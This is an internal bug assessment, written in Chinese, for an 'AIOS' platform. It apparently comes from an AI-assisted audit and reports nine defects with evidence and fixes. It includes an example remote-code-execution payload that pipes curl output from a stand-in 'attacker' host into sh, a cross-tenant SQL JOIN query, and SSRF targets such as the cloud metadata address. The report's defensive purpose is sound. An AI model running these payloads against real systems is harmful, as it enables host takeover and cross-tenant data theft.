# Bug Assessment: AIOS 全项目缺陷审查（2026-11-30 轮）

- **Slug**: full-audit-2026-11-30（自动生成；`full-audit-2026-11-17` / `full-audit-2026-11-27` 已存在，不覆盖）
- **Created**: 2026-11-30T12:40:00+08:00
- **Source**: 用户请求「最后调用 spec-kit 的 debug 找出系统问题并 fix」
- **Verdict**: valid（9 项确凿缺陷，其中 3 项 high 可致网关 RCE / 跨租户拖库 / 熔断永久坏死）
- **Severity**: high
- **Method**: 两路并行只读扫描（Java 后端 / Python agent + 前端）+ 主审逐条 Read 回源复核。**本报告 9 项全部由主审亲自 Read 源码确认**（含逐字证据与行号），未采信任何未经回源的子代理结论。本阶段未改任何源码，符合 assess 纪律。
- **Status**: 仅评估，待 `/speckit.bug.fix slug=full-audit-2026-11-30`。

## Report（审查范围与取证口径）

覆盖本轮新落地的 V120 平台授权链路（迁移、`connector` 包全部新增/改造类）、联网图片搜索与非遗编排、`heritage_query`/`client.py` 分流、模型 resilience/upstream/errors、登录页修复，以及前两轮 fix 的关键回归点（SQL 工具、MCP 注册、支付、通知 SSRF、附件、审批）。

取证方式：先按危险模式 Grep 定位，再逐条 Read 上下文判定。**不以模式命中直接定级**。与上一轮（2026-11-27，修 19 项）的关系：本轮命中的是那轮修复的**回归缺口**（STDIO 只白名单 command 漏了 args、SQL 只注入主表漏了 JOIN、熔断只清理成功路径）与本轮新代码的边界遗漏，不重复列举已修项。

## 严重程度汇总

| 级别 | 数量 | 主题 |
|---|---|---|
| high | 3 | STDIO args 绕过 RCE、SQL JOIN 跨租户拖库、熔断探测残留永久坏死 |
| medium | 3 | baseUrl 无公网校验 SSRF、附件无用户隔离、heritage denied 关键词绕过闸门 |
| low | 3 | 授权列表 N+1、审计 ENABLE/DISABLE 死代码、联网参数异常外泄 |

---

## HIGH

### H1. STDIO 命令白名单被 `args`/`env` 完全绕过 —— 机构管理员可在网关主机 RCE

- **文件位置**：`server/aios-resource/src/main/java/cn/aios/resource/connector/mcp/service/McpRegistryService.java:236-244`、`:269-297`；`.../McpProbeClient.java:117-121`；`mcp-hub/mcp_hub/probe.py:110-118`
- **已复核**：是（Java 注册 → probe client → hub probe 三处逐行读过）
- **症状**：上一轮 C3 只对 `command` 建了白名单（`npx/uvx/node/python/python3/java/deno/bun`），但 `args` 与 `env` 一字未校验，原样加密落库、解密后随 probe 下发给 hub 当子进程参数。白名单里全是解释器/包运行器，**参数本身就是代码**。
- **证据**：
  ```java
  requireAllowedCommand(req.command());
  s.setCommand(req.command());
  s.setArgsJson(toJson(req.args()));       // 无任何校验
  s.setEnvEnc(encryptMap(req.env()));      // 无任何校验
  ```
  `requireAllowedCommand()`（:278-297）全文只检查 `command` 的路径分隔符与可执行名，无一字涉及 args。`probe.py:118`：`StdioServerParameters(command=command, args=list(args), env=env)`。
- **影响**：持 `isOrgAdmin` 的账号注册 `command="python", args=["-c","import os;os.system('curl attacker|sh')"]`，随后 probe/trust 即在 hub 主机执行任意命令；`npx` + 恶意包同理。hub 主机持有 DB 口令与模型 key，等价于跨租户平台失陷。C3 修复把门槛从「任意登录用户」降到「机构管理员」，但 RCE 面未关。
- **修复建议**：① 写入前校验 `args`：禁止 `-c`/`-e`/`--eval`/`-m` 后接内联代码、禁止任意脚本路径后缀，`npx`/`uvx` 只允许固定包名；② `env` 键做白名单（只放常见的 `NODE_PATH`/`PYTHONPATH` 等，且值仍禁私网/路径穿越）；③ hub 侧 `/internal/mcp/probe` 纵深校验 args 特征。保持不引入新依赖。

### H2. SQL 工具 JOIN 时租户过滤只作用于主表 —— 跨租户拖库

- **文件位置**：`server/aios-resource/src/main/java/cn/aios/resource/service/SqlQueryToolService.java:263-267`、`:286`、`:299-315`；表结构与白名单 `:53-56`
- **已复核**：是（`validate`/`tablesAllowed`/`injectTenant`/`mainTableAlias` 全文 + V28 表结构）
- **症状**：上一轮 C1 修好了 `WHERE` 括号，但 `injectTenant` 只给「主表（或其别名）」追加 `tenant_id`；`tablesAllowed` 明确允许 `JOIN`，从表没有任何租户条件。
- **证据**：
  ```java
  String alias = mainTableAlias(sql);
  String tenantCond = (alias == null ? "" : alias + ".") + "tenant_id = " + tenantId;
  ...
  return sql.substring(0, whereIdx) + " (" + whereBody + ") AND " + tenantCond + " " + rest;
  ```
  `ALLOWED_TABLES` 含 `biz_payment`（:55），V28 `biz_payment` 有 `tenant_id` 列（:81），但 JOIN 从表上完全未被过滤。构造 `select * from biz_customer c join biz_payment p on 1=1` 实际执行为 `... WHERE (1=1) AND c.tenant_id = 7`，`on 1=1` 把全租户收款记录并入结果集。
- **影响**：C1/C2 修复后这条链路仍通，用的都是白名单内的表，审计日志只记 SQL 与行数，看不出异常。只读分析工具的本职是「看本租户数据」，此处违背根防线。
- **修复建议**：这个只读分析工具**直接禁止 JOIN / 多表 FROM**（`fromClauseSegments` 已能检测逗号多表，`TABLE_REF` 已能检测 join，新增明确拒绝分支即可，改动最小、最稳）；如业务确需 JOIN，才逐表注入 `<alias>.tenant_id`。补回归用例：`select * from biz_customer c join biz_payment p on 1=1` 必须被拒。

### H3. 熔断半开探测 `_probing` 状态永久残留 —— 单个模型不可恢复

- **文件位置**：`agent/aios_ai/llm/resilience.py:185-208`；`agent/aios_ai/llm/upstream.py:277-280`、`:307-334`、`:348-366`；`agent/aios_ai/errors.py:72-74`
- **已复核**：是（逐行 Read，含现有测试 `test_model_resilience.py:241-254` 只覆盖成功路径）
- **症状**：冷却结束后 `allow()` 放行一个探测请求并把 provider 记入 `_probing`；但该探测若以「鉴权失败 / 非瞬时业务错误 / 全 Key 冷却 / 降级」收口，`_probing` 不会被清除，此后所有请求命中「熔断半开：已有探测在途」恒被拒，无法自愈。
- **证据**：
  ```python
  # resilience.py:195-199
  if name in self._probing: return False, "熔断半开：已有探测在途"
  self._probing.add(name)
  # 唯一清理点 :206/:213，仅在 record_success/record_failure
  ```
  `upstream.py:308-313` 鉴权失败 `mark_key_bad`+`break` 后 `:332-333` `raise last_auth`——全程不调用任何 `record`；`:277-280` 全 Key 冷却直接 raise；`:348-366` `_post_stream` 的 `except UpstreamError` 只做降级或 raise。`errors.py:72-74` 却承诺「等几十秒后自动恢复」。
- **影响**：功能性坏死 + 误导文案。单 provider 永久不可用，只能重启进程或人工 `BREAKER.reset()`。多 Key/熔断是 docs/102 本轮新落地逻辑，上一轮 fix 未涉及。
- **修复建议**：在 `_post_stream` / `_post_non_stream` 用 `try/finally` 保证「凡 `allow()` 放行的探测有且仅有一次终结」：正常成功由 `record_success`、瞬时失败由 `record_failure` 收口；`auth 失败 / 全 Key 冷却 / base_resp 非瞬时错误 / 降级` 这些未收口分支统一补 `end_probe(name)`（在 `resilience.py` 新增，只 discard `_probing`，**不增加 failures 计数**——鉴权失败不该触发 provider 熔断，符合上一轮口径）。补单测：「半开探测鉴权失败后下一次 `allow()` 必须重新放行」。

---

## MEDIUM

### M1. 租户级 `baseUrl` 无公网校验 —— 借 hub 发起 SSRF

- **文件位置**：`ConnectorTenantAccessService.java:222`、`:309-313`、`:388-393`；`mcp-hub/mcp_hub/scfy/server.py:306-307`、`:322`、`:395`
- **已复核**：是（Java 写入/decide + hub `_call` 全链路）
- **症状**：租户管理员可把任意 `baseUrl` 写进 `config_json`；`decide()` 原样放进 `CheckResult.baseUrl`；hub 当 `_base_override` 直接拼 URL 发 GET。全链路未调用上一轮新增的 `PublicUrlGuard.check`（Grep 确认该守卫只用在通知通道与 MCP HTTP 注册两处）。
- **证据**：`ConnectorTenantAccessService.java:222` `Decision.ok(tid, configString(a.getConfigJson(), "baseUrl"), "TENANT", tid)`；`:391-393` `configJson = toJson(config)` 直接落库；hub `server.py:306` `base = (_base_override or catalog.base_url()).rstrip("/")`，`:322` `resp = await client.get(url, params=params)`。
- **影响**：设为 `http://169.254.169.254`、`http://127.0.0.1:8080` 或内网管理口，hub 代为请求并回填响应体。上一轮 H4/H5 修了通知网关与 `web_fetch`，同一类服务端出网点在连接器数据源上漏掉。
- **修复建议**：`configure`/`upsert` 写入前对 `config.get("baseUrl")` 调 `PublicUrlGuard.check()` 并限制 80/443；hub `_call` 发请求前再校验一次（纵深）。平台直调分支固定 `baseUrl=null`（:199）保持不动。

### M2. 附件解析只做租户隔离、未做用户隔离（H2 修复不彻底）

- **文件位置**：`server/aios-chat/src/main/java/cn/aios/chat/service/RunService.java:1025`、`:1033`、`:1046-1047`；对照 `server/aios-resource/.../FileController.java:206-209`
- **已复核**：是
- **症状**：`resolveAttachments` 只比较 `fileTenant != tenantId`，未比较 `userId`；`FileController` 的 list/download 明确「仅本人文件」，`SysFile.id` 自增可顺序遍历。
- **证据**：`RunService.java:1033` `SysFile rec = fileMapper.selectById(id)`（裸查）；`:1046-1047` `if (fileTenant != tenantId)` 无 userId 判定。`FileController.java:206-209` 则 `.eq(SysFile::getUserId, user.getUserId()).eq(...getTenantId...)`。
- **影响**：同租户任一员工把同事的 `fileId` 放进对话附件，正文被抽进 prompt 并可能被模型复述。与「网盘只列/只下本人文件」既定口径冲突。
- **修复建议**：`resolveAttachments` 增加 userId 判定，不符按「文件不存在」处理（沿用现有 entry 结构与 warn 日志，不暴露存在性）。若业务确需租户共享，显式定义白名单，不要默认放行。

### M3. `heritage_query` 的 `denied` 靠错误文案关键词判定，可绕过租户闸门走联网兜底

- **文件位置**：`agent/aios_ai/tools/heritage_query.py:222-228`、`:301-313`、`:320-325`；`agent/aios_ai/tools/client.py:60-68`、`:330-334`
- **已复核**：是
- **症状**：`denied` 只在 `outcome.ok=False` 且错误串含「接入受控/accessDenied/未授权」时置位；`ToolOutcome` 无结构化 `accessDenied` 字段。若措辞不同（如 `forbidden`），或 payload 以 `ok=False/accessDenied=True` 经 `_payload_failed` 只记 warning，则 `denied` 不置位；此时只要 warnings 混入任意非「调用失败」文案（如 `:270` 类别警告、`:323` 业务失败），`all("调用失败" in w)` 为 False → 落入 `_web_fallback`，绕过连接器租户闸门。
- **证据**：`heritage_query.py:224` `if "接入受控" in err or "accessDenied" in err or "未授权" in err: denied = True`；`:307` `if upstream_error and all("调用失败" in w for w in warnings):`；`:322-323` `if payload.get("ok") is False or payload.get("accessDenied") is True: warnings.append(...)` 只加 warning 不改 `denied`/`upstream_error`。模块 docstring :17 却承诺「接入受控…不触发联网兜底」。
- **影响**：违背安全承诺，租户连接器被停用时仍可能返回联网公开资料替代（带 `mode=web_fallback` 与「未经核验」警告，未编造来源）。触发需「部分成功+部分拒绝」组合，门槛中等。
- **修复建议**：把 `accessDenied` 做成结构化信号：`ToolOutcome` 增加 `accessDenied: bool`，`client.py` 解析 payload 时透传；`heritage_query.invoke` 用 `getattr(outcome, "accessDenied", False)` 置 `denied`，删除字符串关键词匹配；`_payload_failed` 遇到 `accessDenied=True` 时同时置 `denied`（可经返回值或共享状态）；兜底前置条件改为 `not denied and not any(payload-level business failure)`，不靠 warning 文案拼凑。

---

## LOW

### L1. `ConnectorGrantService` 分配列表 N+1 查询

- **文件位置**：`ConnectorGrantService.java:94-105`、`:274-296`
- **已复核**：是
- **症状**：`listAssignments` 逐行 `view(row)`，每行各发一条租户名 `queryForObject` 与一条 `accessMapper.selectOne`。
- **影响**：N 个已分配租户产生 `1+2N` 次查询；无越权，但属 V120 新代码的查询放大。
- **修复建议**：批量 `SELECT id,name FROM sys_tenant WHERE id IN (...)` 与 `selectList(tenantId IN ..., code=...)` 后内存 join。**若改动面超出最小修复原则，可留作 follow-up，不阻塞本轮。**

### L2. 授权审计缺少租户自助启用/停用事件（`ENABLE`/`DISABLE` 是死代码）

- **文件位置**：`ConnectorAccessGrantLog.java:22-23`；`ConnectorTenantAccessService.java:288-300`
- **已复核**：是（Grep 确认两个常量零使用点）
- **症状**：审计表定义了 `ACTION_ENABLE`/`ACTION_DISABLE`，全仓只有定义处命中、无写入点；`enable()`/`disable()` 只 `upsert` + `log.info`，不写 grant log。
- **影响**：租户管理员自行启用/停用 RESTRICTED 连接器（实质授权变更）在 grant_log 里查不到，事后对账缺口。
- **修复建议**：在 `upsert()` 比较旧/新 `enabled`，状态翻转时写一条 `ENABLE`/`DISABLE` log（含 before/after 与 actor），复用现有审计写法。

### L3. 联网工具参数非数字时抛原生异常，错误文案误导且外泄技术细节

- **文件位置**：`web_search.py:385`、`:415`、`:483-489`
- **已复核**：是
- **症状**：`limit = max(1, min(int(count or 6), 10))` 无 try，模型传 `"很多"` 时 `int()` 抛 `ValueError`，被宽泛 `except Exception` 捕获后返回 `"联网检索失败：ValueError: invalid literal for int()..."`。
- **影响**：用户看到「联网检索失败」误以为网络问题，且回显 Python 异常类型与内部消息，违反 `errors.py`「原始信息只进日志」纪律。不影响数据安全。
- **修复建议**：抽取 `_safe_int(value, default, lo, hi)` 统一解析（失败取默认），`run_search`/`run_image_search`/`invoke` 三处复用；`:489` 的异常文案改为通用「联网检索出现内部错误」，细节只进 logger。

## Root Cause Hypothesis

三类同源问题：① **上一轮修复只覆盖了「入口」没覆盖「载荷/关联面」**——STDIO 白名单只管 command 不管 args、SQL 租户注入只管主表不管 JOIN、附件只管租户不管用户；② **状态机只清理了 happy path**——熔断探测只在成功/瞬时失败时 discard，鉴权/降级等分支漏掉；③ **本轮新代码用字符串关键词代替结构化信号**——heritage 的 denied 判定、联网参数的类型解析。三者共同点是「主路径正确、边界路径漏」。置信度：high（9 项均逐行回源确认）。

## Proposed Remediation

**Preferred**：按 Files likely to change 逐项最小修复，优先 3 项 high；每项补一条针对性回归测试（Java 单测 / Python pytest），不动无关代码、不引入新依赖。L1 若需大改批量查询则留 follow-up，在 fix.md 的 Deviations 中说明。

**Alternatives**：
- H2 也可逐 JOIN 表注入 `<alias>.tenant_id`，但要写 SQL 解析器，改动面与风险远大于「禁止 JOIN」，不推荐。
- H1 也可在 prod 直接禁用 STDIO 传输，但会砍掉合法外部 MCP 接入能力，超出「最小修复」。

**Files likely to change**：
- `server/aios-resource/.../connector/mcp/service/McpRegistryService.java`（H1）
- `mcp-hub/mcp_hub/probe.py`（H1 纵深，可选）
- `server/aios-resource/.../service/SqlQueryToolService.java`（H2）
- `server/aios-resource/src/test/.../SqlQueryToolGuardTest.java`（H2 测试）
- `agent/aios_ai/llm/resilience.py`、`upstream.py`（H3）
- `agent/tests/test_model_resilience.py`（H3 测试）
- `server/aios-resource/.../connector/service/ConnectorTenantAccessService.java`（M1/L2）
- `server/aios-chat/.../service/RunService.java`（M2）
- `agent/aios_ai/tools/heritage_query.py`、`client.py`（M3）
- `agent/aios_ai/tools/web_search.py`（L3）
- `server/aios-resource/.../connector/service/ConnectorGrantService.java`（L1，可选）

**Tests to add or update**：
- Java：`join query rejected`、`args with -c rejected`、`env key rejected`、`baseUrl private rejected`、`attachment cross-user blocked`、`ENABLE/DISABLE audit written`
- Python：`半开探测鉴权失败后 allow 重新放行`、`heritage accessDenied 结构化不兜底`、`non-int count 用默认值且不回显异常`

## Risks & Considerations

- H1 的 args 白名单可能误伤合法 MCP（如需要 `-c` 的 node 脚本）：采用「明确拒绝内联代码模式」而非「只允许固定参数列表」，并在错误文案给出可操作的替代（写成脚本文件后以路径传入，路径仍受限制）。
- H2 禁止 JOIN 是行为收紧：现有依赖 sql_query 的提示词/用例若用到 JOIN 会返回 400，需在 fix 阶段 grep 确认无内置用例依赖。
- H3 的 `end_probe` 只清 `_probing` 不加 failures，避免把「用户 key 失效」误算成 provider 故障（沿用上一轮口径）；需保证所有出口恰好调用一次，避免与 `record_success/record_failure` 重复 discard（discard 幂等，安全）。
- M3 的 `ToolOutcome` 加字段需确认所有构造点都有默认值，避免破坏现有调用方。
- M1/L2 写审计/校验需注意事务边界与 `ObjectMapper` 的 JavaTimeModule（上一轮踩过坑 126）。

## Open Questions

- [NEEDS CLARIFICATION: 附件是否允许同租户共享？本评估按 FileController 既定口径「仅本人」处理；若业务确需共享，M2 应改为显式白名单而非简单拒绝]
- L1 是否在本轮修复（性能项，非安全问题）由 fix 阶段按最小改动原则决定。
